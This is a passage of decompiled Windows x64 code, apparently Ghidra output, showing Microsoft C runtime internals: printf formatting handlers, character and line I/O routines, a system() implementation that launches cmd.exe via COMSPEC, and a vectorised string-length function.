    if (iVar2 == 2) {
LAB_14000c642:
      bVar6 = false;
    }
    else if ((iVar2 == 3) || (iVar2 == 0xc)) {
      bVar6 = true;
    }
    else {
      if (*(int *)(param_1 + 0x34) == 0xd) goto LAB_14000c642;
      bVar6 = (*(char *)(param_1 + 0x39) + 0x9dU & 0xef) != 0;
    }
    *(longlong *)(param_1 + 0x40) = *(longlong *)(puVar4 + 4);
    uVar1 = *puVar4;
    uVar5 = (ulonglong)uVar1;
    if (bVar6) {
      *(undefined1 *)(param_1 + 0x4c) = 1;
      uVar5 = (ulonglong)(uVar1 >> 1);
      goto LAB_14000c66e;
    }
  }
  *(undefined1 *)(param_1 + 0x4c) = 0;
LAB_14000c66e:
  *(int *)(param_1 + 0x48) = (int)uVar5;
  return CONCAT71((int7)(uVar5 >> 8),1);
}


// Function: FUN_14000c674

undefined8 FUN_14000c674(ulonglong *param_1)

{
  double *pdVar1;
  longlong *plVar2;
  bool bVar3;
  byte bVar4;
  char cVar5;
  int iVar6;
  ulonglong *puVar7;
  ulonglong uVar8;
  char *pcVar9;
  undefined1 (*pauVar10) [16];
  byte *pbVar11;
  longlong lVar12;
  byte bVar13;
  uint uVar14;
  byte *pbVar15;
  ulonglong uVar16;
  double local_res8;
  
  *(uint *)(param_1 + 5) = (uint)param_1[5] | 0x10;
  iVar6 = (int)param_1[6];
  if (iVar6 < 0) {
    iVar6 = (-(uint)((*(char *)((longlong)param_1 + 0x39) + 0xbfU & 0xdf) != 0) & 0xfffffff9) + 0xd;
    *(int *)(param_1 + 6) = iVar6;
  }
  else if ((iVar6 == 0) &&
          ((*(char *)((longlong)param_1 + 0x39) == 'g' ||
           (*(char *)((longlong)param_1 + 0x39) == 'G')))) {
    *(undefined4 *)(param_1 + 6) = 1;
    iVar6 = 1;
  }
  bVar3 = FUN_14000acf0((longlong)(param_1 + 10),(longlong)(iVar6 + 0x15d),param_1[1]);
  uVar16 = 0x200;
  if (bVar3) {
    uVar14 = (uint)param_1[6];
  }
  else {
    if (param_1[0x8b] == 0) {
      iVar6 = 0x200;
    }
    else {
      iVar6 = (int)(param_1[0x8a] >> 1);
    }
    uVar14 = iVar6 - 0x15d;
    *(uint *)(param_1 + 6) = uVar14;
  }
  puVar7 = (ulonglong *)param_1[0x8b];
  if ((ulonglong *)param_1[0x8b] == (ulonglong *)0x0) {
    puVar7 = param_1 + 10;
  }
  param_1[8] = (ulonglong)puVar7;
  pdVar1 = (double *)param_1[3];
  param_1[3] = (ulonglong)(pdVar1 + 1);
  pauVar10 = (undefined1 (*) [16])param_1[0x8b];
  local_res8 = *pdVar1;
  if (pauVar10 == (undefined1 (*) [16])0x0) {
    puVar7 = param_1 + 0x4a;
    pauVar10 = (undefined1 (*) [16])(param_1 + 10);
    uVar8 = 0x200;
  }
  else {
    puVar7 = (ulonglong *)(*pauVar10 + (param_1[0x8a] >> 1));
    uVar8 = param_1[0x8a] >> 1;
    uVar16 = param_1[0x8a] >> 1;
  }
  FUN_140011b68(&local_res8,pauVar10,uVar16,(char *)puVar7,uVar8,
                (int)*(char *)((longlong)param_1 + 0x39),uVar14,*param_1,1,(longlong *)param_1[1]);
  uVar14 = (uint)param_1[5] >> 5;
  uVar16 = (ulonglong)uVar14;
  if (((uVar14 & 1) != 0) && ((int)param_1[6] == 0)) {
    plVar2 = (longlong *)param_1[1];
    if ((char)plVar2[5] == '\0') {
      FUN_14000cb00(plVar2);
    }
    pbVar15 = (byte *)param_1[8];
    plVar2 = (longlong *)plVar2[3];
    uVar8 = (ulonglong)*pbVar15;
    if (*(char *)(uVar8 + plVar2[0x22]) != 'e') {
      do {
        pbVar15 = pbVar15 + 1;
        uVar8 = (ulonglong)*pbVar15;
      } while ((*(byte *)(*plVar2 + uVar8 * 2) & 4) != 0);
    }
    bVar3 = *(char *)(uVar8 + plVar2[0x22]) == 'x';
    if (bVar3) {
      uVar8 = (ulonglong)pbVar15[2];
    }
    pbVar11 = pbVar15 + 2;
    if (!bVar3) {
      pbVar11 = pbVar15;
    }
    bVar4 = **(byte **)plVar2[0x1f];
    uVar16 = CONCAT71((int7)((ulonglong)plVar2[0x1f] >> 8),bVar4);
    *pbVar11 = bVar4;
    do {
      pbVar11 = pbVar11 + 1;
      bVar4 = *pbVar11;
      uVar16 = CONCAT71((int7)(uVar16 >> 8),bVar4);
      bVar13 = (byte)uVar8;
      *pbVar11 = bVar13;
      uVar8 = (ulonglong)bVar4;
    } while (bVar13 != 0);
  }
  bVar4 = *(char *)((longlong)param_1 + 0x39) + 0xb9;
  uVar16 = CONCAT71((int7)(uVar16 >> 8),bVar4);
  if (((bVar4 & 0xdf) == 0) &&
     (uVar14 = (uint)param_1[5] >> 5, uVar16 = (ulonglong)uVar14, (uVar14 & 1) == 0)) {
    plVar2 = (longlong *)param_1[1];
    if ((char)plVar2[5] == '\0') {
      FUN_14000cb00(plVar2);
    }
    uVar16 = FUN_14000bab8((char *)param_1[8],plVar2 + 3);
  }
  pcVar9 = (char *)param_1[8];
  cVar5 = *pcVar9;
  if (cVar5 == '-') {
    *(uint *)(param_1 + 5) = (uint)param_1[5] | 0x40;
    pcVar9 = pcVar9 + 1;
    param_1[8] = (ulonglong)pcVar9;
    cVar5 = *pcVar9;
  }
  if (((byte)(cVar5 + 0xb7U) < 0x26) &&
     ((0x2100000021U >> ((ulonglong)(byte)(cVar5 + 0xb7U) & 0x3f) & 1) != 0)) {
    *(uint *)(param_1 + 5) = (uint)param_1[5] & 0xfffffff7;
    *(undefined1 *)((longlong)param_1 + 0x39) = 0x73;
  }
  lVar12 = -1;
  do {
    lVar12 = lVar12 + 1;
  } while (pcVar9[lVar12] != '\0');
  *(int *)(param_1 + 9) = (int)lVar12;
  return CONCAT71((int7)(uVar16 >> 8),1);
}


// Function: FUN_14000c8d0

undefined8 FUN_14000c8d0(longlong param_1)

{
  undefined1 *puVar1;
  undefined1 uVar2;
  ushort *puVar3;
  undefined1 *puVar4;
  int iVar5;
  undefined4 extraout_var;
  undefined8 uVar6;
  longlong lVar7;
  undefined1 (*pauVar8) [32];
  undefined1 *puVar9;
  ulonglong uVar10;
  
  iVar5 = *(int *)(param_1 + 0x34);
  if ((iVar5 == 2) ||
     (((iVar5 != 3 && (iVar5 != 0xc)) &&
      ((*(int *)(param_1 + 0x34) == 0xd || ((*(char *)(param_1 + 0x39) + 0x9dU & 0xef) == 0)))))) {
    puVar4 = *(undefined1 **)(param_1 + 0x18);
    puVar1 = puVar4 + 8;
    puVar9 = *(undefined1 **)(param_1 + 0x458);
    if (*(undefined1 **)(param_1 + 0x458) == (undefined1 *)0x0) {
      puVar9 = (undefined1 *)(param_1 + 0x50);
    }
    *(undefined1 **)(param_1 + 0x18) = puVar1;
    uVar2 = *puVar4;
    uVar6 = CONCAT71((int7)((ulonglong)puVar1 >> 8),uVar2);
    *puVar9 = uVar2;
    *(undefined4 *)(param_1 + 0x48) = 1;
  }
  else {
    puVar3 = *(ushort **)(param_1 + 0x18);
    *(ushort **)(param_1 + 0x18) = puVar3 + 4;
    pauVar8 = *(undefined1 (**) [32])(param_1 + 0x458);
    if (pauVar8 == (undefined1 (*) [32])0x0) {
      pauVar8 = (undefined1 (*) [32])(param_1 + 0x50);
      uVar10 = 0x200;
    }
    else {
      uVar10 = *(ulonglong *)(param_1 + 0x450) >> 1;
    }
    iVar5 = FUN_140011e50((int *)(param_1 + 0x48),pauVar8,uVar10,*puVar3,*(longlong **)(param_1 + 8)
                         );
    uVar6 = CONCAT44(extraout_var,iVar5);
    if (iVar5 != 0) {
      *(undefined1 *)(param_1 + 0x38) = 1;
    }
  }
  lVar7 = *(longlong *)(param_1 + 0x458);
  if (*(longlong *)(param_1 + 0x458) == 0) {
    lVar7 = param_1 + 0x50;
  }
  *(longlong *)(param_1 + 0x40) = lVar7;
  return CONCAT71((int7)((ulonglong)uVar6 >> 8),1);
}


// Function: FUN_14000c9a4

ulonglong FUN_14000c9a4(longlong param_1)

{
  undefined8 *puVar1;
  ulonglong *puVar2;
  longlong lVar3;
  bool bVar4;
  undefined7 extraout_var;
  ulonglong uVar5;
  int iVar6;
  
  puVar1 = *(undefined8 **)(param_1 + 0x18);
  *(undefined8 **)(param_1 + 0x18) = puVar1 + 1;
  puVar2 = (ulonglong *)*puVar1;
  bVar4 = FUN_140012614();
  if ((int)CONCAT71(extraout_var,bVar4) == 0) goto LAB_14000c9c9;
  iVar6 = *(int *)(param_1 + 0x34);
  if (iVar6 < 6) {
    if (iVar6 != 5) {
      if (iVar6 != 0) {
        if (iVar6 == 1) {
          uVar5 = CONCAT71(extraout_var,*(undefined1 *)(param_1 + 0x20));
          *(undefined1 *)puVar2 = *(undefined1 *)(param_1 + 0x20);
          goto LAB_14000ca42;
        }
        iVar6 = iVar6 + -2;
        if (iVar6 == 0) {
          uVar5 = (ulonglong)*(ushort *)(param_1 + 0x20);
          *(ushort *)puVar2 = *(ushort *)(param_1 + 0x20);
          goto LAB_14000ca42;
        }
        goto LAB_14000ca31;
      }
LAB_14000ca53:
      uVar5 = (ulonglong)*(uint *)(param_1 + 0x20);
      *(uint *)puVar2 = *(uint *)(param_1 + 0x20);
      goto LAB_14000ca42;
    }
  }
  else if (((iVar6 != 6) && (iVar6 != 7)) && (iVar6 = iVar6 + -9, iVar6 != 0)) {
LAB_14000ca31:
    if (iVar6 == 1) goto LAB_14000ca53;
    if (iVar6 != 2) {
LAB_14000c9c9:
      lVar3 = *(longlong *)(param_1 + 8);
      *(undefined1 *)(lVar3 + 0x30) = 1;
      *(undefined4 *)(lVar3 + 0x2c) = 0x16;
      uVar5 = FUN_14000ee40((wchar_t *)0x0,(wchar_t *)0x0,(wchar_t *)0x0,0,0,
                            *(longlong **)(param_1 + 8));
      return uVar5 & 0xffffffffffffff00;
    }
  }
  uVar5 = (ulonglong)*(int *)(param_1 + 0x20);
  *puVar2 = uVar5;
LAB_14000ca42:
  *(undefined1 *)(param_1 + 0x38) = 1;
  return CONCAT71((int7)(uVar5 >> 8),1);
}


// Function: FUN_14000ca5c

undefined8 FUN_14000ca5c(longlong param_1)

{
  int iVar1;
  longlong *plVar2;
  int iVar3;
  ulonglong uVar4;
  wchar_t *pwVar5;
  
  plVar2 = *(longlong **)(param_1 + 0x18);
  *(longlong **)(param_1 + 0x18) = plVar2 + 1;
  pwVar5 = (wchar_t *)*plVar2;
  iVar1 = *(int *)(param_1 + 0x34);
  iVar3 = *(int *)(param_1 + 0x30);
  if (*(int *)(param_1 + 0x30) == -1) {
    iVar3 = 0x7fffffff;
  }
  *(wchar_t **)(param_1 + 0x40) = pwVar5;
  if ((iVar1 == 2) ||
     (((iVar1 != 3 && (iVar1 != 0xc)) &&
      ((*(int *)(param_1 + 0x34) == 0xd || ((*(char *)(param_1 + 0x39) + 0x9dU & 0xef) == 0)))))) {
    if ((undefined1 (*) [32])pwVar5 == (undefined1 (*) [32])0x0) {
      *(char **)(param_1 + 0x40) = "(null)";
      pwVar5 = (wchar_t *)"(null)";
    }
    uVar4 = FUN_14000d270((undefined1 (*) [32])pwVar5,(longlong)iVar3);
  }
  else {
    if ((undefined1 (*) [32])pwVar5 == (undefined1 (*) [32])0x0) {
      pwVar5 = L"(null)";
      *(wchar_t **)(param_1 + 0x40) = L"(null)";
    }
    *(undefined1 *)(param_1 + 0x4c) = 1;
    uVar4 = FUN_14000d400((undefined1 (*) [32])pwVar5,(longlong)iVar3);
  }
  *(int *)(param_1 + 0x48) = (int)uVar4;
  return CONCAT71((int7)(uVar4 >> 8),1);
}


// Function: FUN_14000cb00

void FUN_14000cb00(longlong *param_1)

{
  longlong lVar1;
  
  lVar1 = FUN_14000aa78(param_1);
  param_1[3] = *(longlong *)(lVar1 + 0x90);
  param_1[4] = *(longlong *)(lVar1 + 0x88);
  FUN_140010fb4(lVar1,param_1 + 3,param_1[1]);
  FUN_140011020(lVar1,param_1 + 4,param_1[1]);
  if ((*(uint *)(lVar1 + 0x3a8) & 2) == 0) {
    *(uint *)(lVar1 + 0x3a8) = *(uint *)(lVar1 + 0x3a8) | 2;
    *(undefined1 *)(param_1 + 5) = 2;
  }
  return;
}


// Function: validate_stream_is_ansi_if_required

/* Library Function - Single Match
    public: static bool __cdecl
   __acrt_stdio_char_traits<char>::validate_stream_is_ansi_if_required(struct _iobuf * __ptr64
   const)
   
   Libraries: Visual Studio 2017 Release, Visual Studio 2019 Release */

bool __cdecl __acrt_stdio_char_traits<char>::validate_stream_is_ansi_if_required(_iobuf *param_1)

{
  bool bVar1;
  uint uVar2;
  __acrt_ptd *p_Var3;
  undefined *puVar4;
  undefined *puVar5;
  
  if ((*(uint *)((longlong)&param_1->_base + 4) >> 0xc & 1) == 0) {
    uVar2 = _fileno(param_1);
    puVar5 = &DAT_14004b1f0;
    if (uVar2 + 2 < 2) {
      puVar4 = &DAT_14004b1f0;
    }
    else {
      puVar4 = (undefined *)
               ((&DAT_14004c520)[(longlong)(int)uVar2 >> 6] + (ulonglong)(uVar2 & 0x3f) * 0x48);
    }
    if (puVar4[0x39] == '\0') {
      if (1 < uVar2 + 2) {
        puVar5 = (undefined *)
                 ((&DAT_14004c520)[(longlong)(int)uVar2 >> 6] + (ulonglong)(uVar2 & 0x3f) * 0x48);
      }
      if ((puVar5[0x3d] & 1) == 0) goto LAB_14000cc0c;
    }
    p_Var3 = FUN_14000f0a0();
    *(undefined4 *)p_Var3 = 0x16;
    FUN_14000eef8();
    bVar1 = false;
  }
  else {
LAB_14000cc0c:
    bVar1 = true;
  }
  return bVar1;
}


// Function: FUN_14000cc14

void FUN_14000cc14(longlong *param_1,byte *param_2,int param_3,int *param_4,longlong param_5)

{
  undefined8 uVar1;
  ulonglong uVar2;
  byte *pbVar3;
  
  pbVar3 = param_2 + param_3;
  uVar1 = *(undefined8 *)(param_5 + 0x2c);
  do {
    if (param_2 == pbVar3) {
LAB_14000ccc6:
      *(undefined8 *)(param_5 + 0x2c) = uVar1;
      return;
    }
    if ((((*(uint *)(*param_1 + 0x14) >> 0xc & 1) == 0) || (*(longlong *)(*param_1 + 8) != 0)) &&
       (uVar2 = FUN_14000d194(*param_2,(FILE *)*param_1,param_5), (int)uVar2 == -1)) {
      if ((*(char *)(param_5 + 0x30) == '\0') || (*(int *)(param_5 + 0x2c) != 0x2a)) {
        *param_4 = -1;
        goto LAB_14000ccc6;
      }
      if ((((*(uint *)(*param_1 + 0x14) >> 0xc & 1) != 0) && (*(longlong *)(*param_1 + 8) == 0)) ||
         (uVar2 = FUN_14000d194(0x3f,(FILE *)*param_1,param_5), (int)uVar2 != -1))
      goto LAB_14000ccb2;
      *param_4 = -1;
    }
    else {
LAB_14000ccb2:
      *param_4 = *param_4 + 1;
    }
    param_2 = param_2 + 1;
  } while( true );
}


// Function: FUN_14000cce4

undefined4
FUN_14000cce4(undefined8 param_1,longlong param_2,longlong param_3,undefined4 *param_4,
             undefined8 param_5)

{
  undefined4 uVar1;
  longlong lVar2;
  undefined4 uVar3;
  undefined4 uVar4;
  undefined4 uVar5;
  longlong local_res8;
  undefined8 local_res10;
  longlong local_res18;
  undefined8 local_res20;
  longlong local_98 [2];
  undefined1 local_88;
  undefined4 local_80;
  undefined4 uStack_7c;
  undefined4 uStack_78;
  undefined4 uStack_74;
  char local_70;
  undefined4 local_6c;
  char local_68;
  undefined4 local_64;
  char local_60;
  longlong local_58;
  longlong local_50;
  longlong *local_48;
  longlong *local_40;
  undefined8 *local_38;
  longlong *local_30;
  undefined8 *local_28;
  
  local_98[0] = 0;
  local_88 = 0;
  local_70 = '\0';
  local_68 = '\0';
  local_60 = '\0';
  if (param_4 == (undefined4 *)0x0) {
    uVar1 = PTR_PTR_14004b398._0_4_;
    uVar3 = PTR_PTR_14004b398._4_4_;
    uVar4 = PTR_DAT_14004b3a0._0_4_;
    uVar5 = PTR_DAT_14004b3a0._4_4_;
    if (DAT_14004c410 != 0) goto LAB_14000cd2d;
  }
  else {
    uVar1 = *param_4;
    uVar3 = param_4[1];
    uVar4 = param_4[2];
    uVar5 = param_4[3];
  }
  local_70 = '\x01';
  local_80 = uVar1;
  uStack_7c = uVar3;
  uStack_78 = uVar4;
  uStack_74 = uVar5;
LAB_14000cd2d:
  local_res20 = param_5;
  local_res8 = param_2;
  local_res10 = param_1;
  local_res18 = param_3;
  if ((param_2 == 0) || (param_3 == 0)) {
    local_68 = '\x01';
    local_6c = 0x16;
    FUN_14000ee40((wchar_t *)0x0,(wchar_t *)0x0,(wchar_t *)0x0,0,0,local_98);
    uVar1 = 0xffffffff;
  }
  else {
    local_48 = &local_res8;
    local_40 = local_98;
    local_38 = &local_res10;
    local_30 = &local_res18;
    local_28 = &local_res20;
    local_58 = param_2;
    local_50 = param_2;
    uVar1 = operator()<>(&param_5,&local_50,&local_48,&local_58);
  }
  uVar3 = local_6c;
  if (local_70 == '\x02') {
    *(uint *)(local_98[0] + 0x3a8) = *(uint *)(local_98[0] + 0x3a8) & 0xfffffffd;
  }
  if (local_68 != '\0') {
    lVar2 = FUN_14000aa78(local_98);
    *(undefined4 *)(lVar2 + 0x20) = uVar3;
  }
  if (local_60 != '\0') {
    lVar2 = FUN_14000aa78(local_98);
    *(undefined4 *)(lVar2 + 0x24) = local_64;
  }
  return uVar1;
}


// Function: FUN_14000ce08

/* WARNING: Function: __security_check_cookie replaced with injection: security_check_cookie */

ulonglong FUN_14000ce08(longlong param_1)

{
  undefined4 uVar1;
  int iVar2;
  __acrt_ptd *p_Var3;
  HANDLE pvVar4;
  undefined1 auStackY_68 [32];
  undefined1 (*local_38) [16];
  undefined1 (*local_30) [16];
  undefined *local_28;
  longlong local_20;
  undefined8 local_18;
  ulonglong local_10;
  
  local_10 = DAT_14004b040 ^ (ulonglong)auStackY_68;
  pvVar4 = (HANDLE)0x0;
  local_38 = (undefined1 (*) [16])0x0;
  iVar2 = FUN_140012900(&local_38,(ulonglong *)0x0,(byte *)"COMSPEC");
  if (iVar2 == 0x16) {
                    /* WARNING: Subroutine does not return */
    _invoke_watson((wchar_t *)0x0,(wchar_t *)0x0,(wchar_t *)0x0,0,0);
  }
  if (param_1 == 0) {
    if (local_38 != (undefined1 (*) [16])0x0) {
      iVar2 = FUN_1400136e4((char *)local_38,0);
      FUN_14000f150(local_38);
      pvVar4 = (HANDLE)(ulonglong)(iVar2 == 0);
      goto LAB_14000cf1a;
    }
  }
  else {
    local_30 = local_38;
    local_28 = &DAT_1400206d0;
    local_18 = 0;
    local_20 = param_1;
    if (local_38 != (undefined1 (*) [16])0x0) {
      p_Var3 = FUN_14000f0a0();
      uVar1 = *(undefined4 *)p_Var3;
      p_Var3 = FUN_14000f0a0();
      *(undefined4 *)p_Var3 = 0;
      pvVar4 = thunk_FUN_140012960(0,local_30,(longlong *)&local_30,(longlong *)0x0);
      if ((int)pvVar4 != -1) {
        p_Var3 = FUN_14000f0a0();
        *(undefined4 *)p_Var3 = uVar1;
        goto LAB_14000cf15;
      }
      p_Var3 = FUN_14000f0a0();
      if ((*(int *)p_Var3 != 2) && (p_Var3 = FUN_14000f0a0(), *(int *)p_Var3 != 0xd)) {
        FUN_14000f150(local_38);
        pvVar4 = (HANDLE)0xffffffff;
        goto LAB_14000cf1a;
      }
      p_Var3 = FUN_14000f0a0();
      *(undefined4 *)p_Var3 = uVar1;
    }
    local_30 = (undefined1 (*) [16])0x1400206c8;
    pvVar4 = thunk_FUN_14001307c(0,(undefined1 (*) [16])"cmd.exe",(longlong *)&local_30,
                                 (longlong *)0x0);
  }
LAB_14000cf15:
  FUN_14000f150(local_38);
LAB_14000cf1a:
  return (ulonglong)pvVar4 & 0xffffffff;
}


// Function: FUN_14000cf50

char * FUN_14000cf50(char *param_1,int param_2,_iobuf *param_3)

{
  bool bVar1;
  __acrt_ptd *p_Var2;
  ulonglong uVar3;
  char *pcVar4;
  char *pcVar5;
  int iVar6;
  
  if ((param_1 != (char *)0x0) || (bVar1 = false, param_2 == 0)) {
    bVar1 = true;
  }
  if (((bVar1) && (-1 < param_2)) && (param_3 != (_iobuf *)0x0)) {
    if (param_2 != 0) {
      FUN_14000a840((longlong)param_3);
      bVar1 = __acrt_stdio_char_traits<char>::validate_stream_is_ansi_if_required(param_3);
      pcVar5 = (char *)0x0;
      if (bVar1) {
        pcVar4 = param_1;
        for (iVar6 = 1; iVar6 != param_2; iVar6 = iVar6 + 1) {
          uVar3 = _fgetc_nolock(param_3);
          if ((int)uVar3 == -1) {
            if (pcVar4 == param_1) goto LAB_14000d016;
            break;
          }
          *pcVar4 = (char)uVar3;
          pcVar4 = pcVar4 + 1;
          if ((char)uVar3 == '\n') break;
        }
        *pcVar4 = '\0';
        pcVar5 = param_1;
      }
LAB_14000d016:
      FUN_14000a84c((longlong)param_3);
      return pcVar5;
    }
  }
  else {
    p_Var2 = FUN_14000f0a0();
    *(undefined4 *)p_Var2 = 0x16;
    FUN_14000eef8();
  }
  return (char *)0x0;
}


// Function: FUN_14000d030

ulonglong FUN_14000d030(byte param_1,FILE *param_2,longlong *param_3)

{
  char **ppcVar1;
  bool bVar2;
  uint uVar3;
  ulonglong uVar4;
  undefined *puVar5;
  undefined *puVar6;
  undefined1 auStackY_48 [32];
  
  if (param_2 == (FILE *)0x0) {
    *(undefined1 *)(param_3 + 6) = 1;
    *(undefined4 *)((longlong)param_3 + 0x2c) = 0x16;
    FUN_14000ee40((wchar_t *)0x0,(wchar_t *)0x0,(wchar_t *)0x0,0,0,param_3);
    return 0xffffffff;
  }
  FUN_14000a840((longlong)param_2);
  if ((*(uint *)((longlong)&param_2->_base + 4) >> 0xc & 1) == 0) {
    uVar3 = _fileno(param_2);
    if (uVar3 + 2 < 2) {
      puVar6 = &DAT_14004b1f0;
    }
    else {
      puVar6 = (undefined *)
               ((&DAT_14004c520)[(longlong)(int)uVar3 >> 6] + (ulonglong)(uVar3 & 0x3f) * 0x48);
    }
    puVar5 = &DAT_14004b1f0;
    if (puVar6[0x39] == '\0') {
      if (1 < uVar3 + 2) {
        puVar5 = (undefined *)
                 ((&DAT_14004c520)[(longlong)(int)uVar3 >> 6] + (ulonglong)(uVar3 & 0x3f) * 0x48);
      }
      if ((puVar5[0x3d] & 1) == 0) goto LAB_14000d119;
    }
    bVar2 = false;
  }
  else {
LAB_14000d119:
    bVar2 = true;
  }
  if (bVar2) {
    ppcVar1 = &param_2->_base;
    *(int *)ppcVar1 = *(int *)ppcVar1 + -1;
    if (*(int *)ppcVar1 < 0) {
      uVar4 = FUN_1400139a0(param_1,param_2,param_3);
      uVar4 = uVar4 & 0xffffffff;
    }
    else {
      *param_2->_ptr = param_1;
      param_2->_ptr = param_2->_ptr + 1;
      uVar4 = (ulonglong)param_1;
    }
    FUN_14000a84c((longlong)param_2);
  }
  else {
    *(undefined1 *)(param_3 + 6) = 1;
    *(undefined4 *)((longlong)param_3 + 0x2c) = 0x16;
    FUN_14000ee40((wchar_t *)0x0,(wchar_t *)0x0,(wchar_t *)0x0,0,0,param_3);
    FUN_14001d388(auStackY_48,(PVOID)0x14000d159);
    uVar4 = 0xffffffff;
  }
  return uVar4;
}


// Function: FUN_14000d194

ulonglong FUN_14000d194(byte param_1,FILE *param_2,longlong param_3)

{
  char **ppcVar1;
  uint *puVar2;
  bool bVar3;
  undefined8 uVar4;
  
  ppcVar1 = &param_2->_base;
  *(int *)ppcVar1 = *(int *)ppcVar1 + -1;
  if (-1 < *(int *)ppcVar1) {
    *param_2->_ptr = param_1;
    param_2->_ptr = param_2->_ptr + 1;
    return (ulonglong)param_1;
  }
  _fileno(param_2);
  if (((ulonglong)param_2->_base & 0x600000000) == 0) {
    *(undefined4 *)(param_3 + 0x2c) = 9;
  }
  else {
    if ((*(uint *)((longlong)&param_2->_base + 4) >> 0xc & 1) == 0) {
      if (((ulonglong)param_2->_base & 0x100000000) != 0) {
        bVar3 = FUN_140013918((longlong *)param_2);
        *(undefined4 *)&param_2->_base = 0;
        if (!bVar3) goto LAB_1400139d2;
        param_2->_ptr = *(char **)&param_2->_cnt;
        LOCK();
        puVar2 = (uint *)((longlong)&param_2->_base + 4);
        *puVar2 = *puVar2 & 0xfffffffe;
        UNLOCK();
      }
      LOCK();
      puVar2 = (uint *)((longlong)&param_2->_base + 4);
      *puVar2 = *puVar2 | 2;
      UNLOCK();
      LOCK();
      puVar2 = (uint *)((longlong)&param_2->_base + 4);
      *puVar2 = *puVar2 & 0xfffffff7;
      UNLOCK();
      *(undefined4 *)&param_2->_base = 0;
      if ((((ulonglong)param_2->_base & 0x4c000000000) == 0) &&
         (uVar4 = FUN_14001262c(param_2), (char)uVar4 == '\0')) {
        __acrt_stdio_allocate_buffer_nolock(&param_2->_ptr);
      }
      bVar3 = FUN_140013820(param_1,param_2,(longlong *)param_3);
      if (bVar3) {
        return (ulonglong)param_1;
      }
      goto LAB_1400139d2;
    }
    *(undefined4 *)(param_3 + 0x2c) = 0x22;
  }
  *(undefined1 *)(param_3 + 0x30) = 1;
LAB_1400139d2:
  LOCK();
  puVar2 = (uint *)((longlong)&param_2->_base + 4);
  *puVar2 = *puVar2 | 0x10;
  UNLOCK();
  return 0xffffffff;
}


// Function: _fputchar

/* Library Function - Single Match
    _fputchar
   
   Libraries: Visual Studio 2015 Release, Visual Studio 2017 Release, Visual Studio 2019 Release */

int __cdecl _fputchar(int _Ch)

{
  FILE *pFVar1;
  ulonglong uVar2;
  
  pFVar1 = (FILE *)FUN_14000a7d0(1);
  uVar2 = FUN_14000d1d0((byte)_Ch,pFVar1);
  return (int)uVar2;
}


// Function: FUN_14000d1d0

ulonglong FUN_14000d1d0(byte param_1,FILE *param_2)

{
  ulonglong uVar1;
  longlong lVar2;
  longlong local_48 [2];
  undefined1 local_38;
  undefined *local_30;
  undefined *puStack_28;
  char local_20;
  undefined4 local_1c;
  char local_18;
  undefined4 local_14;
  char local_10;
  
  local_48[0] = 0;
  local_20 = DAT_14004c410 == 0;
  local_38 = 0;
  local_18 = '\0';
  local_10 = '\0';
  if ((bool)local_20) {
    local_30 = PTR_PTR_14004b398;
    puStack_28 = PTR_DAT_14004b3a0;
  }
  uVar1 = FUN_14000d030(param_1,param_2,local_48);
  if (local_20 == '\x02') {
    *(uint *)(local_48[0] + 0x3a8) = *(uint *)(local_48[0] + 0x3a8) & 0xfffffffd;
  }
  if (local_18 != '\0') {
    lVar2 = FUN_14000aa78(local_48);
    *(undefined4 *)(lVar2 + 0x20) = local_1c;
  }
  if (local_10 != '\0') {
    lVar2 = FUN_14000aa78(local_48);
    *(undefined4 *)(lVar2 + 0x24) = local_14;
  }
  return uVar1 & 0xffffffff;
}


// Function: FUN_14000d270

ulonglong FUN_14000d270(undefined1 (*param_1) [32],ulonglong param_2)

{
  undefined1 auVar1 [32];
  undefined1 (*pauVar2) [32];
  ulonglong uVar3;
  undefined1 (*pauVar4) [32];
  ulonglong uVar5;
  undefined1 auVar6 [16];
  
  if (4 < DAT_14004b0a8) {
    uVar3 = (ulonglong)((uint)param_1 & 0x1f);
    uVar5 = 0;
    if (uVar3 != 0) {
      uVar5 = 0x20 - uVar3;
    }
    if (param_2 < uVar5) {
      uVar5 = param_2;
    }
    for (pauVar2 = param_1;
        (pauVar2 != (undefined1 (*) [32])(*param_1 + uVar5) && ((*pauVar2)[0] != '\0'));
        pauVar2 = (undefined1 (*) [32])(*pauVar2 + 1)) {
    }
    uVar3 = (longlong)pauVar2 - (longlong)param_1;
    if (uVar3 == uVar5) {
      pauVar4 = (undefined1 (*) [32])
                ((longlong)pauVar2 +
                ((param_2 - uVar5) - (ulonglong)((uint)(param_2 - uVar5) & 0x1f)));
      while ((pauVar2 != pauVar4 &&
             (auVar1 = vpcmpeqb_avx2(SUB6432(ZEXT1664((undefined1  [16])0x0),0),*pauVar2),
             (((((((((((((((((((((((((((((((SUB321(auVar1 >> 7,0) & 1) == 0 &&
                                          (SUB321(auVar1 >> 0xf,0) & 1) == 0) &&
                                         (SUB321(auVar1 >> 0x17,0) & 1) == 0) &&
                                        (SUB321(auVar1 >> 0x1f,0) & 1) == 0) &&
                                       (SUB321(auVar1 >> 0x27,0) & 1) == 0) &&
                                      (SUB321(auVar1 >> 0x2f,0) & 1) == 0) &&
                                     (SUB321(auVar1 >> 0x37,0) & 1) == 0) &&
                                    (SUB321(auVar1 >> 0x3f,0) & 1) == 0) &&
                                   (SUB321(auVar1 >> 0x47,0) & 1) == 0) &&
                                  (SUB321(auVar1 >> 0x4f,0) & 1) == 0) &&
                                 (SUB321(auVar1 >> 0x57,0) & 1) == 0) &&
                                (SUB321(auVar1 >> 0x5f,0) & 1) == 0) &&
                               (SUB321(auVar1 >> 0x67,0) & 1) == 0) &&
                              (SUB321(auVar1 >> 0x6f,0) & 1) == 0) &&
                             (SUB321(auVar1 >> 0x77,0) & 1) == 0) &&
                            SUB321(auVar1 >> 0x7f,0) == '\0') && (SUB321(auVar1 >> 0x87,0) & 1) == 0
                           ) && (SUB321(auVar1 >> 0x8f,0) & 1) == 0) &&
                         (SUB321(auVar1 >> 0x97,0) & 1) == 0) && (SUB321(auVar1 >> 0x9f,0) & 1) == 0
                        ) && (SUB321(auVar1 >> 0xa7,0) & 1) == 0) &&
                      (SUB321(auVar1 >> 0xaf,0) & 1) == 0) && (SUB321(auVar1 >> 0xb7,0) & 1) == 0)
                    && SUB321(auVar1 >> 0xbf,0) == '\0') && (SUB321(auVar1 >> 199,0) & 1) == 0) &&
                  (SUB321(auVar1 >> 0xcf,0) & 1) == 0) && (SUB321(auVar1 >> 0xd7,0) & 1) == 0) &&
                (SUB321(auVar1 >> 0xdf,0) & 1) == 0) && (SUB321(auVar1 >> 0xe7,0) & 1) == 0) &&
              (SUB321(auVar1 >> 0xef,0) & 1) == 0) && (SUB321(auVar1 >> 0xf7,0) & 1) == 0) &&
